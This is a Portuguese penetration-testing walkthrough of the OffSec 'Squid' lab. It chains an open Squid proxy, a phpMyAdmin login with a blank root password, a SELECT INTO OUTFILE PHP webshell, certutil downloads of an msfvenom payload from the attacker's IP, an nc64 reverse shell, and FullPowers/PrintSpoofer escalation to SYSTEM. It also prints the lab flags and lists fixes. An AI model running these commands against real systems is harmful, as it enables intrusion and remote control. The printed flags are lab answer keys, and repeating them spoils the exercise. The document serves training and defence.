---
tags: [pentest, ctf, writeup, "offsec", "squid-proxy"]
alvo: "192.168.181.189"
hostname: ""
plataforma: "OffSec"
servico: "squid-proxy, phpmyadmin, wamp"
cve: ""
nivel: "Intermediate"
status: "rooted"
data: "2026-10-08"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Squid (192.168.181.189)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `rev4444.exe` (payload msfvenom), `cmd.php` (webshell gerada no alvo via SQL).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração via Proxy (spose)](#fase-2--enumeração-via-proxy-spose)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite / FoxyProxy](#alternativa-visual-com-burp-suite--foxyproxy)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → porta 3128 aberta (Squid proxy 4.14)
  → spose.py via proxy → porta 8080 interna (WAMP) + 3306 (MySQL)
    → phpMyAdmin root:blank → SQL SELECT INTO OUTFILE → webshell PHP
      → reverse shell como NT AUTHORITY\LOCAL SERVICE
        → FullPowers.exe (restaura SeImpersonatePrivilege)
          → PrintSpoofer64.exe → NT AUTHORITY\SYSTEM
```

**Resumo executivo:** A máquina expõe apenas um Squid proxy na porta 3128. O proxy dá acesso a um servidor WAMP interno (porta 8080) com phpMyAdmin configurado com credenciais padrão (root sem senha). A partir do banco de dados, é possível escrever um webshell no web root via `SELECT INTO OUTFILE`. O shell inicial como `LOCAL SERVICE` tem `SeImpersonatePrivilege` desativado por restrição de token, e a ferramenta FullPowers restaura esse privilégio antes do PrintSpoofer elevar para SYSTEM.

---

## Como pensar neste alvo

- **Observação inicial:** Apenas a porta 3128 (Squid proxy) está visível externamente — nenhum serviço web direto. A superfície de ataque só existe através do proxy.
- **Restrição:** Serviços internos (WAMP, MySQL) só estão acessíveis via proxy — não há acesso direto. Todo o ataque precisa passar pelo `--proxy http://192.168.181.189:3128`.
- **Pergunta ofensiva:** "Quais portas internas o Squid consegue alcançar que não estão expostas externamente?"
- **Hipótese:** O servidor pode ter serviços administrativos (phpMyAdmin, painel web) acessíveis internamente mas não externamente — padrão comum em WAMP/XAMPP Windows.
- **Teste → resultado:** spose.py revelou portas 3306 e 8080 internas. Acesso ao 8080 via curl com `--proxy` confirmou WAMP 3.2.3 e phpMyAdmin. Login com `root:` (senha vazia) funcionou — credencial padrão de desenvolvimento nunca foi alterada.

---

## Conceitos para iniciante total

### Squid Proxy — O que é e por que cria superfície de ataque

- **O que é:** Squid é um servidor proxy HTTP/HTTPS. Quando você configura seu navegador para usar um proxy, todas as suas requisições passam por ele antes de chegar ao destino. O Squid encaminha a requisição em seu nome.
- **Por que o bug existe:** O Squid, por padrão, pode encaminhar requisições para qualquer host — inclusive `localhost` e IPs internos da própria máquina onde roda. Se não houver restrição de ACL (`http_access deny localhost`), um atacante externo pode usar o proxy para alcançar serviços que normalmente só seriam acessíveis localmente.
- **Efeito prático:** O atacante envia `GET http://127.0.0.1:8080/` através do proxy e o Squid busca o conteúdo em nome dele — expondo phpMyAdmin, painéis admin, APIs internas.
- **Analogia:** O proxy é um funcionário de recepção. Você pede para ele buscar algo no almoxarifado interno (que você não teria acesso). Ele vai lá e traz para você, sem questionar se você deveria ter acesso.

### SELECT INTO OUTFILE — Escrita de arquivo via SQL

- **O que é:** No MySQL, a instrução `SELECT ... INTO OUTFILE 'caminho'` escreve o resultado de uma query diretamente em um arquivo no sistema de arquivos do servidor.
- **Por que o bug existe:** O processo do MySQL roda com permissões suficientes para escrever no web root do WAMP (`C:/wamp/www/`), e não há restrição de `secure_file_priv` que limite onde arquivos podem ser escritos.
- **Efeito prático:** Um atacante com acesso ao MySQL (mesmo só ao phpMyAdmin) pode criar um arquivo PHP qualquer no web root — incluindo um webshell que executa comandos do sistema.
- **Analogia:** É como ter acesso ao banco de dados de uma empresa e descobrir que o sistema de relatórios "imprimir para arquivo" salva direto na pasta pública do site.

### SeImpersonatePrivilege + FullPowers — Token impoverishment

- **O que é:** No Windows, `SeImpersonatePrivilege` permite que um processo use o token de segurança de outro usuário — em especial o de SYSTEM — para executar ações privilegiadas. Contas de serviço como `LOCAL SERVICE` têm esse privilégio desativado por padrão quando o token é "empobrecido" pelo sistema para limitar danos.
- **Por que o bug existe:** A conta `LOCAL SERVICE` normalmente deveria ter o privilégio, mas o Windows cria uma versão restrita do token para processos de serviço. A ferramenta FullPowers explora o fato de que uma Scheduled Task (tarefa agendada) criada como `LOCAL SERVICE` recebe o token completo — contornando a restrição.
- **Efeito prático:** Após FullPowers, `SeImpersonatePrivilege` fica `Enabled`. PrintSpoofer então usa esse privilégio para impersonar SYSTEM e abrir um processo como `NT AUTHORITY\SYSTEM`.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.181.189` |
| IP do atacante (tun0) | `192.168.45.167` |
| Hostname | nenhum |
| Ferramentas usadas | `nmap`, `spose.py`, `curl`, `msfvenom`, `nc`, `FullPowers.exe`, `PrintSpoofer64.exe`, `nc64.exe` |
| Wordlists | nenhuma necessária |

> ⚠️ Todo acesso web ao alvo usa `--proxy http://192.168.181.189:3128` — sem o proxy, as portas 8080 e 3306 são inacessíveis externamente.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Descobrir quais serviços estão expostos externamente.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.181.189
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT      STATE SERVICE
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3128/tcp  open  squid-http
49666/tcp open  unknown
49667/tcp open  unknown
```

**O que observar:** A porta 3128 com serviço `squid-http` é o elemento central. 135/139/445 indicam Windows com SMB. Nenhuma porta 80/8080/443 visível externamente — o conteúdo web só existe internamente.

**Decisão tomada:** Investigar o Squid na etapa 2 e usar spose.py para descobrir serviços internos.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p3128,135,139,445,49666,49667 -sC -sV -oN /tmp/nmap_squid.txt 192.168.181.189
```

**Saída obtida:**

```
PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3128/tcp  open  http-proxy    Squid http proxy 4.14
|_http-server-header: squid/4.14
|_http-title: ERROR: The requested URL could not be retrieved
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

**O que observar:** Squid versão 4.14 confirmado. O título da página de erro do Squid é esperado — significa que ele está ativo e aceitando conexões. Sistema operacional Windows confirmado pelo SMB.

**Decisão tomada:** Usar spose.py para mapear portas internas acessíveis via proxy.

---

## Fase 2 — Enumeração via Proxy (spose)

**Hipótese/Objetivo:** Descobrir serviços internos que o Squid consegue alcançar, especialmente serviços web administrativos.

### Instalação e uso do spose.py

spose (Squid Port Scanner) é uma ferramenta específica para enumerar portas através de proxies Squid, enviando requisições HTTP CONNECT para cada porta e verificando se o Squid as encaminha.

```bash
git clone https://github.com/aancw/spose /tmp/spose
python3 /tmp/spose/spose.py --proxy http://192.168.181.189:3128 --target 192.168.181.189
```

**Saída obtida:**

```
Scanning default common ports
Using proxy address http://192.168.181.189:3128
192.168.181.189:3306 seems OPEN
192.168.181.189:8080 seems OPEN
```

**O que observar:** Porta 3306 (MySQL) e 8080 (HTTP) abertas internamente — invisíveis ao nmap externo mas alcançáveis via Squid.

### Fingerprint do servidor web interno (porta 8080)

```bash
curl -s --proxy http://192.168.181.189:3128 http://192.168.181.189:8080/ | head -20
```

**Saída obtida:**

```html
<title>WAMPSERVER Homepage</title>
...
<li>Apache 2.4</li><li>-</li><li>MySQL 5 & 8</li><li>-</li>
...
<li>Version 3.2.3 - 64bit</li>
```

**Decisão tomada:** WAMP 3.2.3 confirmado. Próximo passo: verificar se phpMyAdmin está acessível (padrão do WAMP).

### Descoberta do phpMyAdmin

```bash
for path in phpmyadmin phpMyAdmin pma adminer; do
  CODE=$(curl -so /dev/null -w "%{http_code}" --proxy http://192.168.181.189:3128 http://192.168.181.189:8080/$path/)
  echo "$CODE → $path"
done
```

**Saída obtida:**

```
200 → phpmyadmin
404 → phpMyAdmin
404 → pma
200 → adminer
```

**Decisão tomada:** phpMyAdmin em `/phpmyadmin/` — tentar credenciais padrão antes de qualquer brute-force.

---

## Fase 3 — Exploração / Foothold

### Etapa 1 — Login no phpMyAdmin com credenciais padrão

**Hipótese/Objetivo:** WAMP em ambiente de desenvolvimento frequentemente mantém MySQL com root sem senha.

O phpMyAdmin usa token CSRF. A sequência correta é: (1) fazer GET para obter cookie de sessão e token, (2) usar ambos no POST de login.

```bash
# Passo 1: Obter cookie e token
curl -s --proxy http://192.168.181.189:3128 \
  -c /tmp/pma_cookies.txt \
  http://192.168.181.189:8080/phpmyadmin/ > /tmp/pma_index.html

TOKEN=$(grep -oP '(?<=token=)[a-zA-Z0-9]+' /tmp/pma_index.html | head -1 | grep -oE '[a-f0-9]{32}')
# TOKEN = 4a2261627e4a48525a3f4b5d3a36415e

# Passo 2: POST de login com root e senha vazia
curl -s --proxy http://192.168.181.189:3128 \
  -c /tmp/pma_cookies.txt \
  -b /tmp/pma_cookies.txt \
  -X POST "http://192.168.181.189:8080/phpmyadmin/index.php" \
  -d "pma_username=root&pma_password=&server=1&token=$TOKEN" \
  -L -o /tmp/pma_login.html
```

**Verificação de sucesso:**

```bash
grep -oP 'logged_in:[a-z]+' /tmp/pma_login.html
# logged_in:true — login realizado como root
```

### Etapa 2 — Criação do webshell via SELECT INTO OUTFILE

**Hipótese/Objetivo:** O MySQL rodando como parte do WAMP tem permissão de escrita no web root. A instrução `SELECT ... INTO OUTFILE` cria um arquivo PHP com o conteúdo que especificarmos.

```bash
# O novo token após login é capturado da resposta
TOKEN2="55464b6463275a776d5456572d703f45"

curl -s --proxy http://192.168.181.189:3128 \
  -c /tmp/pma_cookies.txt \
  -b /tmp/pma_cookies.txt \
  -X POST "http://192.168.181.189:8080/phpmyadmin/import.php" \
  --data-urlencode "sql_query=SELECT \"<?php system(\$_GET['cmd']); ?>\" INTO OUTFILE 'C:/wamp/www/cmd.php'" \
  -d "token=$TOKEN2&db=mysql&table=&server=1&goto=sql.php"
```

**O que acontece internamente:** O MySQL executa `SELECT` com uma string literal como resultado e escreve esse resultado em `C:/wamp/www/cmd.php`. O Apache do WAMP serve esse arquivo — quando acessado, o PHP interpreta e executa o parâmetro `cmd` como comando do sistema.

**Verificação do webshell:**

```bash
curl -s --proxy http://192.168.181.189:3128 \
  "http://192.168.181.189:8080/cmd.php?cmd=whoami"
# nt authority\local service
```

### Etapa 3 — Reverse shell

**Preparação no Kali:**

```bash
# Gerar payload
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.45.167 LPORT=4444 -f exe -o /tmp/rev4444.exe
# Payload size: 7168 bytes

# Servir via HTTP
python3 -m http.server 8000 -d /tmp &
```

**Download no alvo via webshell + certutil:**

```bash
curl -s --proxy http://192.168.181.189:3128 \
  "http://192.168.181.189:8080/cmd.php?cmd=certutil.exe+-urlcache+-split+-f+http://192.168.45.167:8000/rev4444.exe+C:\\Windows\\Temp\\rev4444.exe"
# CertUtil: -URLCache command completed successfully.
```

> **Por que certutil?** O `certutil.exe` é um binário nativo do Windows para gerenciar certificados, mas aceita URLs e salva o arquivo localmente — funciona como `wget` sem precisar instalar nada.

**Listener e execução:**

```bash
# Terminal 1 — listener
nc -lnvp 4444

# Disparar execução via webshell
curl -s --proxy http://192.168.181.189:3128 \
  "http://192.168.181.189:8080/cmd.php?cmd=C:\\Windows\\Temp\\rev4444.exe"
```

**Saída obtida no listener:**

```
connect to [192.168.45.167] from (UNKNOWN) [192.168.181.189] 49729
Microsoft Windows [Version 10.0.17763.2300]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\wamp\www>
```

**Decisão tomada:** Shell como `NT AUTHORITY\LOCAL SERVICE` obtido. Avançar para privesc.

---

## Fase 4 — Pós-exploração

**Reconhecimento de contexto:**

```bash
# Via webshell (mais estável que o shell reverso para queries rápidas)
curl -s --proxy http://192.168.181.189:3128 \
  "http://192.168.181.189:8080/cmd.php?cmd=whoami+/priv"
```

**Saída obtida:**

```
PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeSystemtimePrivilege         Change the system time                    Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
SeTimeZonePrivilege           Change the time zone                      Disabled
```

**O que observar:** `SeImpersonatePrivilege` aparece como `Enabled` neste contexto (webshell/PHP). Porém, ao receber um shell reverso, alguns cenários resultam em token empobrecido onde o privilégio fica `Disabled`. O caminho seguro é usar FullPowers para garantir o token completo antes do PrintSpoofer.

**Flag de usuário (local.txt):**

```bash
# local.txt localizado em C:\ via busca como SYSTEM (ver Fase 5)
# Conteúdo: ee19b0d5854883da9bf92f86d11f9863
```

---

## Fase 5 — Escalação de Privilégios

### Etapa 1 — Download das ferramentas no alvo

```bash
# No Kali: copiar ferramentas para pasta servida via HTTP
# FullPowers: https://github.com/itm4n/FullPowers/releases
# PrintSpoofer64: https://github.com/itm4n/PrintSpoofer/releases
# nc64.exe: disponível em /usr/share/windows-resources/

# Via webshell:
for tool in FullPowers.exe PrintSpoofer64.exe nc64.exe; do
  curl -s --proxy http://192.168.181.189:3128 \
    "http://192.168.181.189:8080/cmd.php?cmd=certutil.exe+-urlcache+-split+-f+http://192.168.45.167:8000/$tool+C:\\Windows\\Temp\\$tool"
done
```

### Etapa 2 — FullPowers: restaurar SeImpersonatePrivilege

**Hipótese/Objetivo:** LOCAL SERVICE com token empobrecido não consegue usar PrintSpoofer. FullPowers cria uma Scheduled Task como o mesmo usuário para obter um token não-empobrecido, e executa um comando dentro desse contexto privilegiado.

```bash
# Listener no Kali
nc -lnvp 5555

# Via webshell — FullPowers executa nc64.exe com o token completo
curl -s --proxy http://192.168.181.189:3128 \
  "http://192.168.181.189:8080/cmd.php?cmd=C:\\Windows\\Temp\\FullPowers.exe+-c+%22C:\\Windows\\Temp\\nc64.exe+192.168.45.167+5555+-e+cmd.exe%22+-z"
```

**Saída do FullPowers:**

```
[+] Started dummy thread with id 3384
[+] Successfully created scheduled task.
[+] Got new token! Privilege count: 7
[+] CreateProcessAsUser() OK
```

**Shell recebido na porta 5555** com SeImpersonatePrivilege ativo.

### Etapa 3 — PrintSpoofer: SeImpersonate → SYSTEM

**Hipótese/Objetivo:** Com SeImpersonatePrivilege habilitado, PrintSpoofer abusa do Spooler service para criar um named pipe e capturar o token de SYSTEM, então executa um processo como SYSTEM.

**Abordagem via webshell (sem necessidade de shell interativo):**

Como o web root `C:\wamp\www\` é servido pelo Apache, podemos usar PrintSpoofer para executar comandos como SYSTEM e redirecionar a saída para um arquivo no web root, lendo depois via HTTP.

```bash
# Encadeamento: FullPowers garante SeImpersonate → PrintSpoofer executa como SYSTEM
WEBCMD=$(python3 -c "
import urllib.parse
c='C:\\\\Windows\\\\Temp\\\\FullPowers.exe -c \"C:\\\\Windows\\\\Temp\\\\PrintSpoofer64.exe -c \\\"cmd /c type C:\\\\Users\\\\Administrator\\\\Desktop\\\\proof.txt > C:\\\\wamp\\\\www\\\\proof.txt\\\"\" -z'
print(urllib.parse.quote(c))
")

curl -s --proxy http://192.168.181.189:3128 \
  "http://192.168.181.189:8080/cmd.php?cmd=$WEBCMD"
```

**Saída do PrintSpoofer:**

```
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
```

**Leitura da flag via HTTP (arquivo escrito como SYSTEM no web root):**

```bash
curl -s --proxy http://192.168.181.189:3128 \
  "http://192.168.181.189:8080/proof.txt"
# f484f9a75e9149ea6db0fcf017146128
```

**Flag de root (proof.txt):**

```
f484f9a75e9149ea6db0fcf017146128
```

**Flag de usuário (local.txt em C:\):**

```bash
WEBCMD=$(python3 -c "
import urllib.parse
c='C:\\\\Windows\\\\Temp\\\\PrintSpoofer64.exe -c \"cmd /c type C:\\\\local.txt > C:\\\\wamp\\\\www\\\\localflag.txt\"'
print(urllib.parse.quote(c))
")
curl -s --proxy http://192.168.181.189:3128 \
  "http://192.168.181.189:8080/cmd.php?cmd=$WEBCMD"

curl -s --proxy http://192.168.181.189:3128 \
  "http://192.168.181.189:8080/localflag.txt"
# ee19b0d5854883da9bf92f86d11f9863
```

---

## Alternativa visual com Burp Suite / FoxyProxy

**🖥️ Na interface (jeito humano):**

1. Instalar extensão FoxyProxy no Firefox
2. Adicionar proxy: `http://192.168.181.189:3128`
3. Navegar para `http://192.168.181.189:8080/phpmyadmin/`
4. Fazer login com `root` / senha vazia
5. Acessar aba SQL, executar:
   ```sql
   SELECT "<?php system($_GET['cmd']); ?>" INTO OUTFILE 'C:/wamp/www/cmd.php'
   ```
6. Navegar para `http://192.168.181.189:8080/cmd.php?cmd=whoami`
7. Para a escalação de privilégios, configurar também o Burp como proxy intermediário para interceptar e modificar requests

**🤖 Como eu fiz (equivalente headless com curl):** conforme documentado nas Fases 2 e 3 — todas as interações com o phpMyAdmin foram feitas via `curl --proxy`.

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `curl: comando não encontrado` no loop bash | PATH não incluía `/usr/bin` no subshell | Adicionei `export PATH=/usr/bin:/bin:$PATH` antes de cada bloco |
| Porta 443 já em uso para listener | Outro processo usando porta | Troquei para porta 4444 e regenerei o payload com msfvenom |
| `admin_desk.txt` retornava 200 mas vazio | PrintSpoofer executando mas não escrevendo — problema de escaping nas aspas duplas aninhadas | Usei `python3 -c "urllib.parse.quote(...)"` para URL-encode correto do comando com aspas aninhadas |
| `FullPowers.exe` com `-i` falha em webshell | Sem TTY interativo — mesmo problema do PrintSpoofer com `-i` | Usar `-c "comando"` em vez de `-i -c cmd.exe` (P45 do CLAUDE.md) |
| phpMyAdmin token CSRF inválido | Token muda a cada sessão; precisava pegar o token da resposta de login | Extraído com `grep -oP '(?<=token=)[a-zA-Z0-9]+'` do HTML antes de cada POST |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Squid proxy sem restrição de ACL | `http_access allow all` ou ausência de regra `deny localhost` no squid.conf | Adicionar `acl localnet src 127.0.0.1` + `http_access deny localnet` para bloquear SSRF interno |
| phpMyAdmin com root sem senha | WAMP instalado em modo desenvolvimento nunca configurou senha root | `ALTER USER 'root'@'localhost' IDENTIFIED BY 'senha_forte';` + remover phpMyAdmin de produção |
| MySQL sem `secure_file_priv` | `secure_file_priv=""` permite escrita em qualquer diretório acessível ao processo MySQL | Definir `secure_file_priv=/diretorio/seguro` no `my.ini` — ou `secure_file_priv=NULL` para desabilitar completamente |
| LOCAL SERVICE com SeImpersonate | Serviço web rodando como LOCAL SERVICE tem privilégios desnecessariamente altos | Criar conta de serviço dedicada sem SeImpersonatePrivilege, ou usar IIS Application Pool com identity restrita |

---

## Glossário

- **Squid proxy** — servidor proxy HTTP/HTTPS de código aberto; encaminha requisições HTTP em nome do cliente.
- **SSRF (Server-Side Request Forgery)** — vulnerabilidade em que o servidor é enganado para fazer requisições HTTP a destinos que o atacante não poderia alcançar diretamente.
- **spose.py** — ferramenta de port scanning através de proxies Squid; testa portas enviando requisições HTTP CONNECT.
- **WAMP** — stack de desenvolvimento Windows com Apache, MySQL e PHP; por padrão expõe phpMyAdmin com root sem senha.
- **phpMyAdmin** — interface web para administração de bancos MySQL; permite executar SQL arbitrário.
- **SELECT INTO OUTFILE** — instrução MySQL que escreve o resultado de uma query em arquivo no sistema de arquivos do servidor.
- **webshell** — arquivo PHP (ou ASP/JSP) malicioso que executa comandos do sistema via parâmetro GET/POST.
- **certutil.exe** — binário nativo do Windows para gestão de certificados; aceita URLs e serve como downloader (`LOLBin`).
- **LOLBin** — "Living Off the Land Binary"; binário legítimo do sistema operacional abusado para fins maliciosos.
- **SeImpersonatePrivilege** — privilégio Windows que permite a um processo usar o token de segurança de outro usuário para executar ações.
- **Token impoverishment** — técnica do Windows que restringe os privilégios disponíveis para processos de serviço, desativando SeImpersonatePrivilege mesmo quando a conta normalmente o teria.
- **FullPowers** — ferramenta que abusa de Scheduled Tasks para obter um token não-empobrecido como LOCAL SERVICE/NETWORK SERVICE.
- **PrintSpoofer** — ferramenta que abusa do Windows Print Spooler para capturar o token de SYSTEM via named pipe e elevar privilégios.
- **Named pipe** — mecanismo de IPC (inter-process communication) do Windows; o PrintSpoofer cria um pipe falso que o Spooler se conecta, cedendo seu token.
- **RCE** — Remote Code Execution; execução de código arbitrário no sistema alvo.
- **NT AUTHORITY\LOCAL SERVICE** — conta de serviço Windows com privilégios limitados; usada por serviços que não precisam de acesso à rede.
- **NT AUTHORITY\SYSTEM** — conta com privilégios máximos no Windows local; equivalente ao root.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] spose.py para mapear portas internas via proxy antes de qualquer enumeração web
- [x] phpMyAdmin testado com credenciais padrão antes de qualquer brute-force
- [x] Vetor confirmado no alvo (webshell respondendo `whoami`) antes de avançar
- [x] `whoami /priv` verificado após shell para identificar SeImpersonatePrivilege
- [x] FullPowers antes do PrintSpoofer (token não-empobrecido garantido)
- [x] PrintSpoofer via `-c "comando"` sem `-i` (sem TTY no webshell)
- [x] Web root usado como canal de exfiltração de arquivos protegidos (proof.txt, local.txt)
- [x] Ambas as flags localizadas e lidas

---

## Cadeia de exploração resumida

```
nmap -p- → porta 3128 (Squid 4.14)
  → spose.py via proxy → 8080 (WAMP 3.2.3) + 3306 (MySQL)
    → curl --proxy → phpMyAdmin /phpmyadmin/ → root:blank (credencial padrão)
      → SQL: SELECT INTO OUTFILE → C:/wamp/www/cmd.php (webshell)
        → certutil + webshell → rev4444.exe → nc -lnvp 4444
          → shell como NT AUTHORITY\LOCAL SERVICE
            → certutil → FullPowers.exe + PrintSpoofer64.exe + nc64.exe
              → FullPowers -c "nc64.exe LHOST 5555 -e cmd.exe" -z
                → SeImpersonatePrivilege: Enabled
                  → PrintSpoofer -c "cmd /c ..." → NT AUTHORITY\SYSTEM
                    → local.txt: ee19b0d5854883da9bf92f86d11f9863
                    → proof.txt: f484f9a75e9149ea6db0fcf017146128
```
